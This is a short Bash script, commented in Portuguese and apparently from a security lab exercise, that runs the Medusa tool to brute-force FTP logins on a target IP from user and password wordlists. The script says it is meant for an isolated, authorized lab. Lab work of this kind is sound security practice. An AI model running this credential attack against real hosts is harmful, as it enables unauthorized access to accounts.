#!/usr/bin/env bash
# Auditoria de forca bruta FTP com Medusa - APENAS em lab isolado e autorizado.
# Uso: ./bruteforce_ftp.sh <IP_ALVO>
set -euo pipefail

ALVO="${1:-}"
if [[ -z "$ALVO" ]]; then
  echo "Uso: $0 <IP_ALVO>   (ex.: $0 192.168.56.102)" >&2
  exit 1
fi

DIR="$(cd "$(dirname "$0")/.." && pwd)"
USERS="$DIR/wordlists/usuarios.txt"
PASS="$DIR/wordlists/senhas.txt"

# -M ftp : modulo FTP | -t 4 : 4 conexoes paralelas | -f : para na 1a credencial valida por host
medusa -h "$ALVO" -U "$USERS" -P "$PASS" -M ftp -t 4 -f -O "$DIR/ftp_resultado.log"
